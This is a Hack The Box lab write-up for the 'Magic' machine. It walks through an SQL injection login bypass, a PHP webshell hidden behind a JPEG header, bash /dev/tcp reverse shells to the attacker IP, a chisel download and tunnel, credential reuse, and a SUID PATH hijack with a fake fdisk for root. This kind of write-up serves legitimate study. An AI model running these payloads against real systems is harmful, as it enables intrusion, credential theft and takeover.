

# HTB: Magic — Writeup
![](images/1.png)

**Target:** 10.129.7.125  
**Difficulty:** Easy  
**OS:** Linux (Ubuntu 18.04)

---

## 1. Recon
![](images/2.png)
```
┌──(iamwhoiam㉿stp369)-[~/magic]
└─$ sudo ./quickrecon_pro.sh -f -a -m default 10.129.7.125
```

```
[+] Quick scan open ports: 22,80

[*] Services:
   22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
   80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))
```

Two open ports: SSH and a web server. Directory/extension fuzzing turned up a small set of PHP pages:
![](images/3.png)
```
[200] http://10.129.7.125:80/index.php
[200] http://10.129.7.125:80/login.php
[301] http://10.129.7.125:80/assets
[301] http://10.129.7.125:80/images
[302] http://10.129.7.125:80/logout.php
[302] http://10.129.7.125:80/upload.php
```

`login.php` and `upload.php` are the interesting ones — a login form and an authenticated image upload feature.

---

## 2. Foothold — Upload Filter Bypass

Accessing upload.php redirects us to the login page. However, the Gobuster scan identifies an images directory, which may contain useful information considering the website's functionality. Further enumeration of this directory reveals an uploads subdirectory. We should document this finding for future reference.
![](images/4\.png)




Next, we can investigate whether the login mechanism is vulnerable to SQL injection. Testing the Username and Password fields reveals that they are susceptible to SQL injection, as demonstrated by a basic payload such as ' OR 1=1-- -.
![](images/5.png)
![](images/6.png)

### Bypass Filters

To check the filters on upload, the move is to find the POST request where a legitimate image file gets uploaded, catch it in Burp, send it to Repeater, confirm it submits normally, then start changing things to see where it breaks. Sites like this typically run three checks on an upload:

- file extension block/allow lists
- mimetype or [magic bytes](https://en.wikipedia.org/wiki/List_of_file_signatures) matching an allowed type
- the `Content-Type` header on the request must say image

Testing showed two filters in play here: the filename has to end in `.jpg`, `.jpeg`, or `.png`, and the mimetype has to pass for images.

The mimetype check can be beaten by putting PHP code into the middle of a file that still has a valid image header.

A copy of a real image gets renamed to `webshell.php.jpg`, then a one-line PHP webshell gets appended into it.

`````
┌──(iamwhoiam㉿stp369)-[~/magic]
└─$ echo 'FFD8FFDB' | xxd -r -p > webshell.php.jpg

┌──(iamwhoiam㉿stp369)-[~/magic]
└─$ echo '<?=`$_GET[0]`?>' >> webshell.php.jpg

┌──(iamwhoiam㉿stp369)-[~/magic]
└─$ cat webshell.php.jpg
````��<?=`$_GET[0]`?>
`````

The leading bytes (`FFD8FFDB`) are a valid JPEG magic-number header, so the mimetype check passes, while the filename `webshell.php.jpg` still satisfies the extension check — but Apache executes it as PHP because of the `.php` component. The payload itself is a one-liner backtick/shell_exec webshell that takes a command in the `0` GET parameter.

### Getting a Shell

A listener goes up locally, the crafted file gets uploaded through  webshell.php.jpg, and the upload path is hit with a reverse-shell one-liner passed through the `0` parameter:
![](images/8.png)
```
┌──(iamwhoiam㉿stp369)-[~/magic]
└─$ nc -lvnp 369
listening on [any] 369 ...
connect to [10.10.14.229] from (UNKNOWN) [10.129.7.125] 53794
```

Payload sent via the webshell:
![](images/7.png)
```
`bash -c 'bash -i >%26 /dev/tcp/10.10.14.229/369 0>%261'`

```
www-data@magic:/var/www/Magic/images/uploads$ whoami
whoami
www-data
```

Shell as `www-data`.

---

## 3. Enumeration as www-data

```
www-data@magic:/var/www/Magic/images/uploads$ cd ~
cd ~
www-data@magic:/var/www$ ls
ls
Magic
html
```

```
www-data@magic:/var/www$ cd Magic/
cd Magic/
www-data@magic:/var/www/Magic$ ls
ls
assets
db.php5
images
index.php
login.php
logout.php
upload.php
```

`db.php5` (note the non-standard `.php5` extension — one more reason naive extension filters are fragile) holds the database credentials:

```
![](images/9.png)
www-data@magic:/var/www/Magic$ cat db.php5
cat db.php5
```

```php
<?php
class Database
{
    private static $dbName = 'Magic' ;
    private static $dbHost = 'localhost' ;
    private static $dbUsername = 'theseus';
    private static $dbUserPassword = 'iamkingtheseus';
    ...
```

Credentials found: `theseus` / `iamkingtheseus`.

---

## 4. Pivoting to MySQL via Chisel
![](images/12.png)
![](images/11.png)
MySQL is bound to localhost only on the box, so a tunnel is needed to reach it from the attacking machine. A `chisel` binary gets pulled onto the target:

```
www-data@magic:/tmp$ wget http://10.10.14.229:8000/chisel_1.13.1_linux_amd64
wget http://10.10.14.229:8000/chisel_1.13.1_linux_amd64
```

```
www-data@magic:/tmp$ chmod +x chisel_1.13.1_linux_amd64
chmod +x chisel_1.13.1_linux_amd64
www-data@magic:/tmp$ ./chisel_1.13.1_linux_amd64 server -p 8000 -reverse
./chisel_1.13.1_linux_amd64 server -p 8000 -reverse
2026/12/30 01:08:01 server: Reverse tunnelling enabled
2026/12/30 01:08:01 server: Listening on http://0.0.0.0:8000
2026/12/30 01:10:02 server: session#1: Open (user=- addr=10.129.7.125:35368 remotes=R:0.0.0.0:3306:127.0.0.1:3306)
```

With the tunnel up, the attacking box connects straight to the target's local MySQL on the forwarded port:
![](images/13.png)
```
┌──(iamwhoiam㉿stp369)-[~/Downloads]
└─$ mysql -h 127.0.0.1 -P 3306 -u theseus -piamkingtheseus
```

```
MySQL [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| Magic              |
+--------------------+

MySQL [Magic]> show tables;
+-----------------+
| Tables_in_Magic |
+-----------------+
| login           |
+-----------------+

MySQL [Magic]> select * from login;
+----+----------+----------------+
| id | username | password       |
+----+----------+----------------+
|  1 | admin    | Th3s3usW4sK1ng |
+----+----------+----------------+
```

This confirms the site's admin credential, and (along with the matching OS password reused below) points at `theseus` reusing the same password across the app and the Linux account.

---

## 5. User — su to theseus

A PTY upgrade is needed before `su` will work from the non-interactive webshell:
![](images/14.png)
```
www-data@magic:/tmp$ python3 -c 'import pty; pty.spawn("/bin/bash")'
python3 -c 'import pty; pty.spawn("/bin/bash")'
www-data@magic:/tmp$ su theseus
su theseus
Password: Th3s3usW4sK1ng

theseus@magic:/tmp$ whoami
```

```
theseus@magic:~$ cat user.txt
cat user.txt
0bfa1f911748716c9241f071d0437c46
```

**User flag:** `0bfa1f911748716c9241f071d0437c46`

---

## 6. Privilege Escalation — PATH Hijack via `sysinfo`
![](images/15.png)
![](images/16.png)
Looking for SUID binaries:

```
theseus@magic:~$ find / -perm -4000 -exec ls -l {} \; 2>/dev/null
find / -perm -4000 -exec ls -l {} \; 2>/dev/null
```

Among the usual suspects, one entry stands out — a **custom** SUID binary, not part of a standard Ubuntu install:

```
-rwsr-x--- 1 root users 22040 Oct 21  2019 /bin/sysinfo
```

Owned by root, SUID bit set, group `users` — this is the privesc vector. Checking its behavior:

```
theseus@magic:~$ echo $PATH
echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games
```

Running it under `ltrace` shows `sysinfo` calling out to several external tools:
![](images/18.png)
![](images/19.png)
```
theseus@magic:~$ ltrace sysinfo
ltrace sysinfo
...
popen("lshw -short", "r")
...
popen("fdisk -l", "r")
...
popen("cat /proc/cpuinfo", "r")
...
popen("free -h", "r")
```

It calls `lshw`, `fdisk`, and other binaries **by name, not by full path** — classic PATH-hijack territory. Since the binary runs SUID root but trusts `$PATH` to resolve these commands, prepending an attacker-controlled directory to `PATH` lets a malicious `fdisk` get executed as root instead of the real one.

```
theseus@magic:~$ export PATH=/tmp:$PATH
export PATH=/tmp:$PATH
```

A fake `fdisk` reverse-shell payload is dropped first into `/tmp`, then (after `/tmp` noexec/permission issues) into `/dev/shm`, which is reliably executable:
![](images/17.png)
![](images/20.png)
```
theseus@magic:/dev/shm$ echo -e '#!/bin/bash\n\nbash -i >& /dev/tcp/10.10.14.229/369 0>&1' > fdisk
echo -e '#!/bin/bash\n\nbash -i >& /dev/tcp/10.10.14.229/369 0>&1' > fdisk
theseus@magic:/dev/shm$ chmod +x fdisk
chmod +x fdisk
theseus@magic:/dev/shm$ export PATH="/dev/shm:$PATH"
export PATH="/dev/shm:$PATH"
```

With a listener up on the attacking box:
![](images/21.png)
```
theseus@magic:/dev/shm$ sysinfo
sysinfo
```

`sysinfo` runs as SUID root, resolves `fdisk` from `/dev/shm` (now first in `$PATH`) instead of `/sbin/fdisk`, and executes the planted reverse-shell script **as root**:

```
┌──(iamwhoiam㉿stp369)-[~]
└─$ nc -lvnp 369
listening on [any] 369 ...
connect to [10.10.14.229] from (UNKNOWN) [10.129.7.125] 54404
root@magic:/dev/shm# whoami
```

Root shell obtained.

```
root@magic:/dev/shm# cat /root/root.txt
cat /root/root.txt
3f8d0566a14a7d0ab6121e1e1af6d79c
```

**Root flag:** `3f8d0566a14a7d0ab6121e1e1af6d79c`

---
![](images/22.png)
## Summary

|Step|Technique|
|---|---|
|Recon|nmap + directory/extension fuzzing|
|Foothold|Image upload mimetype bypass via embedded PHP + double extension (`webshell.php.jpg`)|
|Credential discovery|Source disclosure of `db.php5` → MySQL creds|
|Pivot|Chisel reverse tunnel to reach localhost-bound MySQL|
|Lateral move|Password reuse: DB admin password worked for the `theseus` Linux account|
|Privesc|Custom SUID binary (`/bin/sysinfo`) resolving helper tools via unsanitized `$PATH`|

**Key takeaways:**

- Upload validation that only checks mimetype/magic-bytes and a filename _suffix_ is bypassable by embedding a payload inside a valid file header and using a double extension.
- Never hardcode credentials in web-accessible source files, and never reuse the same password between an application account and a system account.
- A SUID binary must never call external commands by bare name — always use an absolute path (or explicitly sanitize `$PATH` before executing anything).
